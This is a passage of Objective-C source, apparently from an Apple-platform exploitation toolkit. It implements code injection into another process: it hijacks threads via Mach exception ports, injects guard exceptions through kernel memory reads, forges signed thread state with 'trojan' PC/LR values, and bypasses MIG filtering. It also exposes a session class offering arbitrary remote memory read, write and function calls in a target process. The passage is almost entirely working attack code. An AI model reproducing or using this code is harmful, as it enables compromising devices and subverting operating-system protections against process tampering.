            sign_state(parkSigner, &park, FAKE_PC_TROJAN, FAKE_LR_TROJAN);
            rc_prepare_exception_reply(cand);
            reply_with_state(&callExc, &park);

            RC_DIAG("borrowed-park[%lu] OK thread=0x%llx pc=0x%llx lr=0x%llx",
                    (unsigned long)ci,
                    (unsigned long long)cand,
                    (unsigned long long)park.__pc,
                    (unsigned long long)park.__lr);
            parkedBorrowed = true;
            break;
        }

        if (useMigFilterBypass)
            mig_bypass_pause();

        if (!parkedBorrowed) {
            RC_FAIL_DIAG("borrowed-park exhausted %lu/%lu",
                         (unsigned long)maxTry, (unsigned long)candidates.count);
            RC_DIAG("borrowed-park exhausted %lu candidates — restoring main @0x201",
                    (unsigned long)maxTry);
            fail_after_creator_park(RemoteCallInitFailureCallThread, targetPid);
            return -1;
        }
    }
    (void)parkedViaGuard;

    RC_DIAG("Calling first stable getpid before restoring creator...");
    g_RC_pid = (int)do_remote_call_stable(100, "getpid", 0, 0, 0, 0, 0, 0, 0, 0);
    RC_DIAG("first stable getpid result pid=%d", g_RC_pid);

    // The stable call is the first proof that the synthetic thread is really
    // parked at 0x301 and answers on secondExceptionPort. If it did not,
    // fail while the creator thread can still be restored cleanly.
    if (!g_RC_success || !g_RC_pid) {
        if (!g_RC_borrowedCallThread) {
            g_RC_preferBorrowedCallThread = true;
        }
        RC_FAIL_DIAG("first stable getpid failed (ok=%d pid=%d call=0x%llx bor=%d)",
                     (int)g_RC_success, g_RC_pid,
                     (unsigned long long)g_RC_callThreadAddr, (int)g_RC_borrowedCallThread);
        RC_DIAG("first stable getpid failed (success=%d) — restoring creator",
                (int)g_RC_success);
        fail_after_creator_park(RemoteCallInitFailureCallThread, targetPid);
        return -1;
    }

    RC_DIAG("Calling restore_trojan_thread...");
    if (!restore_trojan_thread(&g_RC_originalState)) {
        RC_FAIL_DIAG("restore original after pthread failed");
        RC_DIAG("restore original after pthread bootstrap failed");
        // Extra thread is live; still tear down cleanly via destroy path later.
        // Original may be stuck — best-effort already tried.
        fail_after_creator_park(RemoteCallInitFailureRestoreOriginal, targetPid);
        return -1;
    }
    RC_DIAG("Original thread restored");

    g_RC_trojanMem = do_remote_call_stable(1000, "mmap", 0, PAGE_SIZE, VM_PROT_READ | VM_PROT_WRITE, MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0, 0, 0);
    RC_DIAG("stable mmap result=0x%llx", (unsigned long long)g_RC_trojanMem);

    do_remote_call_stable(100, "memset", g_RC_trojanMem, 0, PAGE_SIZE, 0, 0, 0, 0, 0);
    RC_DIAG("stable memset done");

    rc_commit_verified_machine_flags();
    g_RC_success = true;
    RC_DEBUG("[%s:%d] Finished successfully\n", __FUNCTION__, __LINE__);

    return 0;
}

static void *rc_selftest_spin(void *arg) {
    volatile int *stopFlag = (volatile int *)arg;
    while (!*stopFlag) {
        usleep(10000);
    }
    return NULL;
}

int rc_run_local_self_test(void) {
    uint64_t selfTask = task_self();
    if (!is_kaddr_valid(selfTask)) {
        RC_DIAG("selftest: selfTask invalid");
        return -1;
    }

    mach_port_t excPort = create_exception_port();
    if (!MACH_PORT_VALID(excPort)) {
        RC_DIAG("selftest: create_exception_port failed");
        return -1;
    }

    // Step 1: test disable_excguard_kill + inject_guard_exception using Mach exception port directly.
    if (disable_excguard_kill(selfTask) != 0) {
        RC_DIAG("selftest: disable_excguard_kill failed");
        destroy_exception_port(excPort);
        return -1;
    }

    mach_exception_code_t guardCode = 0;
    EXC_GUARD_ENCODE_TYPE(guardCode, GUARD_TYPE_MACH_PORT);
    EXC_GUARD_ENCODE_FLAVOR(guardCode, kGUARD_EXC_INVALID_RIGHT);
    EXC_GUARD_ENCODE_TARGET(guardCode, 0xf503ULL);

    volatile int stop1 = 0;
    pthread_t pt1 = NULL;
    if (pthread_create(&pt1, NULL, rc_selftest_spin, (void *)&stop1) != 0 || !pt1) {
        RC_DIAG("selftest: pthread_create 1 failed");
        destroy_exception_port(excPort);
        return -1;
    }
    mach_port_t mt1 = pthread_mach_thread_np(pt1);
    uint64_t kth1 = task_get_ipc_port_kobject(selfTask, mt1);
    kern_return_t kr = thread_set_exception_ports(mt1, EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS,
                                                  excPort, EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                                  ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS || !is_kaddr_valid(kth1)) {
        RC_DIAG("selftest: direct thread_set_exception_ports kr=0x%x kth=0x%llx", kr, (unsigned long long)kth1);
        stop1 = 1; pthread_join(pt1, NULL);
        destroy_exception_port(excPort);
        return -1;
    }
    uint32_t astBefore = kread32(kth1 + off_thread_ast);
    if (!inject_guard_exception(kth1, guardCode)) {
        RC_DIAG("selftest: inject_guard_exception failed");
        stop1 = 1; pthread_join(pt1, NULL);
        destroy_exception_port(excPort);
        return -1;
    }
    ExceptionMessage exc1 = {0};
    bool got1 = wait_exception(excPort, &exc1, 600, false);
    if (got1) {
        clear_guard_exception(kth1);
        reply_with_state(&exc1, &exc1.threadState);
    } else {
        uint32_t astAfter = kread32(kth1 + off_thread_ast);
        clear_guard_exception(kth1);
        RC_DIAG("selftest: direct EXC_GUARD timeout (astOff=0x%x 0x%x->0x%x excOff=0x%x guardOff=0x%x)",
                off_thread_ast, astBefore, astAfter,
                off_thread_mach_exc_info_os_reason, off_task_task_exc_guard);
        (void)thread_set_exception_ports(mt1, EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS,
                                         MACH_PORT_NULL, EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                         ARM_THREAD_STATE64);
        stop1 = 1; pthread_join(pt1, NULL);
        destroy_exception_port(excPort);
        return -1;
    }
    (void)thread_set_exception_ports(mt1, EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS,
                                     MACH_PORT_NULL, EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                     ARM_THREAD_STATE64);
    stop1 = 1; pthread_join(pt1, NULL);
    RC_DIAG("selftest: direct EXC_GUARD OK (pc=0x%llx)", (unsigned long long)native_strip(exc1.threadState.__pc));

    // Step 2: test set_exception_port_on_thread (TRO slot hijack) on a second disposable thread.
    RemoteCallState tmpState = {0};
    tmpState.threadList = [NSMutableArray new];
    RemoteCallState *prevState = remote_call_push_state(&tmpState);

    void *dummyFunc = dlsym(RTLD_DEFAULT, "getpid");
    pthread_t dummy = NULL;
    pthread_create_suspended_np(&dummy, NULL, (void *(*)(void *))dummyFunc, NULL);
    if (dummy) pthread_detach(dummy);
    mach_port_t dummyMach = dummy ? pthread_mach_thread_np(dummy) : MACH_PORT_NULL;
    uint64_t dummyAddr = MACH_PORT_VALID(dummyMach) ? task_get_ipc_port_kobject(selfTask, dummyMach) : 0;
    uint64_t dummyTro = is_kaddr_valid(dummyAddr) ? kread64(dummyAddr + off_thread_t_tro) : 0;
    mach_port_t selfThreadMach = mach_thread_self();
    uint64_t selfThreadAddr = task_get_ipc_port_kobject(selfTask, selfThreadMach);
    uint32_t selfCtid = is_kaddr_valid(selfThreadAddr) ? kread32(selfThreadAddr + off_thread_ctid) : 0;
    mach_port_deallocate(mach_task_self_, selfThreadMach);

    int rc = -1;
    if (is_kaddr_valid(dummyTro) && selfCtid) {
        g_RC_taskAddr = selfTask;
        g_RC_dummyThread = dummy;
        g_RC_dummyThreadMach = dummyMach;
        g_RC_dummyThreadAddr = dummyAddr;
        g_RC_dummyThreadTro = dummyTro;
        g_RC_selfThreadAddr = selfThreadAddr;
        g_RC_selfThreadCtid = selfCtid;

        volatile int stop2 = 0;
        pthread_t pt2 = NULL;
        if (pthread_create(&pt2, NULL, rc_selftest_spin, (void *)&stop2) == 0 && pt2) {
            mach_port_t mt2 = pthread_mach_thread_np(pt2);
            uint64_t kth2 = task_get_ipc_port_kobject(selfTask, mt2);
            bool mt2Exited = true;
            bool mt2PortsCleared = true;
            g_RC_selftestLocalThreadAddr = kth2;
            if (is_kaddr_valid(kth2) && set_exception_port_on_thread(excPort, kth2, false)) {
                mt2PortsCleared = false;
                exception_mask_t masksT[EXC_TYPES_COUNT] = {0};
                mach_port_t portsT[EXC_TYPES_COUNT] = {0};
                exception_behavior_t behavsT[EXC_TYPES_COUNT] = {0};
                thread_state_flavor_t flavsT[EXC_TYPES_COUNT] = {0};
                mach_msg_type_number_t cntT = EXC_TYPES_COUNT;
                (void)thread_get_exception_ports(mt2, EXC_MASK_GUARD, masksT, &cntT, portsT, behavsT, flavsT);
                mach_port_t gotMt2Port = (cntT > 0) ? portsT[0] : MACH_PORT_NULL;
                for (mach_msg_type_number_t pi = 0; pi < cntT; pi++) {
                    if (MACH_PORT_VALID(portsT[pi])) mach_port_deallocate(mach_task_self_, portsT[pi]);
                }

                mach_msg_type_number_t cntD = EXC_TYPES_COUNT;
                exception_mask_t masksD[EXC_TYPES_COUNT] = {0};
                mach_port_t portsD[EXC_TYPES_COUNT] = {0};
                exception_behavior_t behavsD[EXC_TYPES_COUNT] = {0};
                thread_state_flavor_t flavsD[EXC_TYPES_COUNT] = {0};
                (void)thread_get_exception_ports(dummyMach, EXC_MASK_GUARD, masksD, &cntD, portsD, behavsD, flavsD);
                mach_port_t gotDummyPort = (cntD > 0) ? portsD[0] : MACH_PORT_NULL;
                for (mach_msg_type_number_t pi = 0; pi < cntD; pi++) {
                    if (MACH_PORT_VALID(portsD[pi])) mach_port_deallocate(mach_task_self_, portsD[pi]);
                }

                mach_msg_type_number_t cntB = EXC_TYPES_COUNT;
                exception_mask_t masksB[EXC_TYPES_COUNT] = {0};
                mach_port_t portsB[EXC_TYPES_COUNT] = {0};
                exception_behavior_t behavsB[EXC_TYPES_COUNT] = {0};
                thread_state_flavor_t flavsB[EXC_TYPES_COUNT] = {0};
                (void)thread_get_exception_ports(mt2, EXC_MASK_BAD_ACCESS, masksB, &cntB, portsB, behavsB, flavsB);
                mach_port_t gotMt2BadPort = (cntB > 0) ? portsB[0] : MACH_PORT_NULL;
                for (mach_msg_type_number_t pi = 0; pi < cntB; pi++) {
                    if (MACH_PORT_VALID(portsB[pi])) mach_port_deallocate(mach_task_self_, portsB[pi]);
                }

                mt2Exited = false;
                if (inject_guard_exception(kth2, guardCode)) {
                    ExceptionMessage exc2 = {0};
                    if (wait_exception(excPort, &exc2, 600, false)) {
                        clear_guard_exception(kth2);
                        RC_DIAG("selftest: TRO slot EXC_GUARD OK (bad=0x%x guard=0x%x want=0x%x fl=0x%x)",
                                gotMt2BadPort, gotMt2Port, excPort, (unsigned)exc2.threadState.__flags);
                        if (gotMt2BadPort != excPort) {
                            reply_with_state(&exc2, &exc2.threadState);
                            mt2Exited = true;
                            RC_DIAG("selftest: BAD_ACCESS port missing on TRO target (got=0x%x want=0x%x)",
                                    gotMt2BadPort, excPort);
                        } else {
                            arm_thread_state64_internal park = exc2.threadState;
                            sign_state(kth2, &park, FAKE_PC_TROJAN_CREATOR, FAKE_LR_TROJAN_CREATOR);
                            reply_with_state(&exc2, &park);

                            ExceptionMessage excPark = {0};
                            if (wait_exception(excPort, &excPark, 600, false)) {
                                uint64_t parkPC = native_strip(excPark.threadState.__pc);
                                if (parkPC == FAKE_PC_TROJAN_CREATOR) {
                                    arm_thread_state64_internal callSt = excPark.threadState;
                                    sign_state(kth2, &callSt, rc_local_sym("getpid"), FAKE_LR_TROJAN_CREATOR);
                                    reply_with_state(&excPark, &callSt);

                                    ExceptionMessage excRet = {0};
                                    if (wait_exception(excPort, &excRet, 600, false)) {
                                        uint64_t retPC = native_strip(excRet.threadState.__pc);
                                        pid_t gotPid = (pid_t)excRet.threadState.__x[0];
                                        if (retPC == FAKE_LR_TROJAN_CREATOR && gotPid == getpid()) {
                                            RC_DIAG("selftest: TRO roundtrip OK (0x101 -> getpid=%d -> 0x201)", (int)gotPid);
                                            rc = 0;
                                        } else {
                                            RC_DIAG("selftest: TRO getpid ret mismatch pc=0x%llx pid=%d",
                                                    (unsigned long long)retPC, (int)gotPid);
                                        }
                                        (void)thread_set_exception_ports(mt2, EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS,
                                                                         MACH_PORT_NULL, EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                                                         ARM_THREAD_STATE64);
                                        mt2PortsCleared = true;
                                        uint64_t exitSym = rc_local_sym("pthread_exit");
                                        arm_thread_state64_internal exitSt = excRet.threadState;
                                        exitSt.__x[0] = 0;
                                        if (exitSym) {
                                            sign_state(kth2, &exitSt, exitSym, FAKE_LR_TROJAN_CREATOR);
                                            reply_with_state(&excRet, &exitSt);
                                            mt2Exited = true;
                                        }
                                    } else {
                                        RC_DIAG("selftest: TRO getpid wait2 timeout");
                                    }
                                } else {
                                    RC_DIAG("selftest: TRO park wait mismatch exc=%u pc=0x%llx raw=0x%llx lr=0x%llx fl=0x%x",
                                            (unsigned)excPark.exception, (unsigned long long)parkPC,
                                            (unsigned long long)excPark.threadState.__pc,
                                            (unsigned long long)native_strip(excPark.threadState.__lr),
                                            (unsigned)excPark.threadState.__flags);
                                    (void)thread_set_exception_ports(mt2, EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS,
                                                                     MACH_PORT_NULL, EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                                                     ARM_THREAD_STATE64);
                                    mt2PortsCleared = true;
                                    uint64_t exitSym = rc_local_sym("pthread_exit");
                                    arm_thread_state64_internal exitSt = excPark.threadState;
                                    exitSt.__x[0] = 0;
                                    if (exitSym) {
                                        sign_state(kth2, &exitSt, exitSym, FAKE_LR_TROJAN_CREATOR);
                                        reply_with_state(&excPark, &exitSt);
                                        mt2Exited = true;
                                    }
                                }
                            } else {
                                RC_DIAG("selftest: TRO park 0x101 wait timeout");
                            }
                        }
                    } else {
                        clear_guard_exception(kth2);
                        mt2Exited = true;
                        RC_DIAG("selftest: TRO slot wait_exception timeout (mt2_port=0x%x dummy_port=0x%x want=0x%x)",
                                gotMt2Port, gotDummyPort, excPort);
                    }
                } else {
                    mt2Exited = true;
                    RC_DIAG("selftest: inject_guard_exception failed (kth=0x%llx)",
                            (unsigned long long)kth2);
                }
            } else {
                RC_DIAG("selftest: set_exception_port_on_thread failed (lr=0x%llx spill=%d)",
                        (unsigned long long)terminus_tro_lock_return(), terminus_tro_spill_from_fp());
            }
            if (!mt2PortsCleared) {
                (void)thread_set_exception_ports(mt2, EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS,
                                                 MACH_PORT_NULL, EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                                 ARM_THREAD_STATE64);
            }
            stop2 = 1;
            if (mt2Exited) {
                pthread_join(pt2, NULL);
            } else {
                thread_terminate(mt2);
                pthread_detach(pt2);
            }
            g_RC_selftestLocalThreadAddr = 0;
        } else {
            RC_DIAG("selftest: pthread_create pt2 failed");
        }
    } else {
        RC_DIAG("selftest: dummy setup failed (tro=0x%llx ctid=%u)",
                (unsigned long long)dummyTro, (unsigned)selfCtid);
    }

    if (MACH_PORT_VALID(dummyMach)) {
        thread_terminate(dummyMach);
        mach_port_deallocate(mach_task_self_, dummyMach);
    }
    remote_call_pop_state(prevState);
    destroy_exception_port(excPort);
    return rc;
}

int init_remote_call_with_first_exception_timeout(const char* process, bool useMigFilterBypass, int firstExceptionTimeoutMS)
{
    RemoteCallState *state = remote_call_current_state();
    int previousTimeout = state->firstExceptionTimeoutMS;
    state->firstExceptionTimeoutMS = firstExceptionTimeoutMS > 0 ? firstExceptionTimeoutMS : previousTimeout;
    int result = init_remote_call(process, useMigFilterBypass);
    state->firstExceptionTimeoutMS = previousTimeout;
    return result;
}

int init_remote_call_original_thread_only_with_first_exception_timeout(const char* process, bool useMigFilterBypass, int firstExceptionTimeoutMS)
{
    RemoteCallState *state = remote_call_current_state();
    bool previousOriginalThreadOnly = state->originalThreadOnly;
    state->originalThreadOnly = true;
    int result = init_remote_call_with_first_exception_timeout(process, useMigFilterBypass, firstExceptionTimeoutMS);
    state->originalThreadOnly = previousOriginalThreadOnly;
    return result;
}

@implementation RemoteCallSession {
    RemoteCallState _state;
}

- (instancetype)initWithProcess:(NSString *)process useMigFilterBypass:(BOOL)useMigFilterBypass
{
    return [self initWithProcess:process
              useMigFilterBypass:useMigFilterBypass
         firstExceptionTimeoutMS:120000];
}

- (instancetype)initWithProcess:(NSString *)process
              useMigFilterBypass:(BOOL)useMigFilterBypass
         firstExceptionTimeoutMS:(int)firstExceptionTimeoutMS
{
    return [self initWithProcess:process
              useMigFilterBypass:useMigFilterBypass
         firstExceptionTimeoutMS:firstExceptionTimeoutMS
              originalThreadOnly:NO];
}

- (instancetype)initWithProcess:(NSString *)process
              useMigFilterBypass:(BOOL)useMigFilterBypass
         firstExceptionTimeoutMS:(int)firstExceptionTimeoutMS
              originalThreadOnly:(BOOL)originalThreadOnly
{
    self = [super init];
    if (!self)
        return nil;

    memset((void *)&_state, 0, sizeof(_state));
    _state.success = true;
    _state.threadList = [NSMutableArray new];
    _state.firstExceptionTimeoutMS = firstExceptionTimeoutMS > 0 ? firstExceptionTimeoutMS : 120000;
    _state.stableExceptionTimeoutFloorMS = 10000;
    _state.originalThreadOnly = originalThreadOnly;

    const char *processName = process.UTF8String;
    if (!processName)
        return nil;

    RemoteCallState *previous = remote_call_push_state(&_state);
    int result = init_remote_call(processName, useMigFilterBypass);
    if (result != 0) {
        abandon_remote_call();
    }
    remote_call_pop_state(previous);

    if (result != 0)
        return nil;

    return self;
}

- (void)dealloc
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    if (remote_call_has_local_state()) {
        destroy_remote_call();
    }
    remote_call_pop_state(previous);
}

- (uint64_t)taskAddr
{
    return _state.taskAddr;
}

- (uint64_t)trojanMem
{
    return _state.trojanMem;
}

- (int)pid
{
    return _state.pid;
}

- (uint64_t)doRemoteCallStableWithTimeout:(int)timeout
                             functionName:(const char *)name
                                       x0:(uint64_t)x0
                                       x1:(uint64_t)x1
                                       x2:(uint64_t)x2
                                       x3:(uint64_t)x3
                                       x4:(uint64_t)x4
                                       x5:(uint64_t)x5
                                       x6:(uint64_t)x6
                                       x7:(uint64_t)x7
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    uint64_t result = do_remote_call_stable(timeout, name, x0, x1, x2, x3, x4, x5, x6, x7);
    remote_call_pop_state(previous);
    return result;
}

- (uint64_t)doRemoteCallStableWithTimeout:(int)timeout
                          functionAddress:(uint64_t)pcAddr
                             functionName:(const char *)name
                                       x0:(uint64_t)x0
                                       x1:(uint64_t)x1
                                       x2:(uint64_t)x2
                                       x3:(uint64_t)x3
                                       x4:(uint64_t)x4
                                       x5:(uint64_t)x5
                                       x6:(uint64_t)x6
                                       x7:(uint64_t)x7
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    uint64_t result = do_remote_call_stable_addr(timeout, pcAddr, name, x0, x1, x2, x3, x4, x5, x6, x7);
    remote_call_pop_state(previous);
    return result;
}

- (BOOL)remoteRead:(uint64_t)src to:(void *)dst size:(uint64_t)size
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    BOOL result = remote_read(src, dst, size);
    remote_call_pop_state(previous);
    return result;
}

- (uint64_t)remoteRead64:(uint64_t)src
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    uint64_t result = remote_read64(src);
    remote_call_pop_state(previous);
    return result;
}

- (BOOL)remoteWrite:(uint64_t)dst from:(const void *)src size:(uint64_t)size
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    BOOL result = remote_write(dst, src, size);
    remote_call_pop_state(previous);
    return result;
}

- (BOOL)remoteWrite64:(uint64_t)dst value:(uint64_t)val
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    BOOL result = remote_write64(dst, val);
    remote_call_pop_state(previous);
    return result;
}

- (BOOL)remoteWriteString:(uint64_t)dst value:(const char *)str
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    BOOL result = remote_writeStr(dst, str);
    remote_call_pop_state(previous);
    return result;
}

- (int)destroyRemoteCall
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    int result = destroy_remote_call();
    remote_call_pop_state(previous);
    return result;
}

- (void)abandonRemoteCall
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    abandon_remote_call();
    remote_call_pop_state(previous);
}

- (BOOL)hasLocalState
{
    RemoteCallState *previous = remote_call_push_state(&_state);
    BOOL result = remote_call_has_local_state();
    remote_call_pop_state(previous);
    return result;
}

- (RemoteCallState *)remoteCallStatePointer
{
    return &_state;
}

- (RemotePointer *)objectAtIndexedSubscript:(NSUInteger)address
{
    return [[RemotePointer alloc] initWithSession:self address:address];
}

@end

#define REMOTE_POINTER_DEFAULT_STRING_MAX 0x4000
#define REMOTE_POINTER_STRING_CHUNK 0x100

@implementation RemotePointer

- (instancetype)initWithSession:(RemoteCallSession *)session address:(uint64_t)address
{
    self = [super init];
    if (!self)
        return nil;

    _session = session;
    _address = address;
    return self;
}

- (BOOL)readTo:(void *)dst size:(uint64_t)size
{
    return [_session remoteRead:_address to:dst size:size];
}

- (BOOL)writeFrom:(const void *)src size:(uint64_t)size
{
    return [_session remoteWrite:_address from:src size:size];
}

- (BOOL)writeCString:(const char *)string
{
    return [_session remoteWriteString:_address value:string];
}

- (void)setString:(NSString *)string
{
    [self writeCString:string.UTF8String];
}

- (NSString *)string
{
    return [self stringWithMaxLength:REMOTE_POINTER_DEFAULT_STRING_MAX];
}

- (NSString *)stringWithMaxLength:(size_t)maxLength
{
    if (!_session || !_address || maxLength == 0)
        return nil;

    char *buf = (char *)calloc(maxLength + 1, 1);
    if (!buf)
        return nil;

    size_t copied = 0;
    while (copied < maxLength) {
        size_t chunk = REMOTE_POINTER_STRING_CHUNK;
        if (chunk > maxLength - copied)
            chunk = maxLength - copied;

        uint64_t current = _address + copied;
        size_t pageRemaining = (size_t)(PAGE_SIZE - (current & PAGE_MASK));
        if (chunk > pageRemaining)
            chunk = pageRemaining;

        if (![_session remoteRead:_address + copied to:buf + copied size:chunk]) {
            free(buf);
            return nil;
        }

        char *end = memchr(buf + copied, 0, chunk);
        if (end) {
            size_t length = (size_t)(end - buf);
            NSString *result = [[NSString alloc] initWithBytes:buf length:length encoding:NSUTF8StringEncoding];
            free(buf);
            return result;
        }

        copied += chunk;
    }

    NSString *result = [[NSString alloc] initWithBytes:buf length:maxLength encoding:NSUTF8StringEncoding];
    free(buf);
    return result;
}

- (void)setValue8:(uint8_t)value
{
    [self writeFrom:&value size:sizeof(value)];
}

- (uint8_t)value8
{
    uint8_t value = 0;
    [self readTo:&value size:sizeof(value)];
    return value;
}

- (void)setValue16:(uint16_t)value
{
    [self writeFrom:&value size:sizeof(value)];
}

- (uint16_t)value16
{
    uint16_t value = 0;
    [self readTo:&value size:sizeof(value)];
    return value;
}

- (void)setValue32:(uint32_t)value
{
    [self writeFrom:&value size:sizeof(value)];
}

- (uint32_t)value32
{
    uint32_t value = 0;
    [self readTo:&value size:sizeof(value)];
    return value;
}

- (void)setValue64:(uint64_t)value
{
    [self writeFrom:&value size:sizeof(value)];
}

- (uint64_t)value64
{
    uint64_t value = 0;
    [self readTo:&value size:sizeof(value)];
    return value;
}

@end

void remote_call_with_session(RemoteCallSession *session, void (^block)(void))
{
    if (!block)
        return;

    if (!session) {
        block();
        return;
    }

    RemoteCallState *state = [session remoteCallStatePointer];
    RemoteCallState *previous = remote_call_push_state(state);
    @try {
        block();
    } @finally {
        remote_call_pop_state(previous);
    }
}
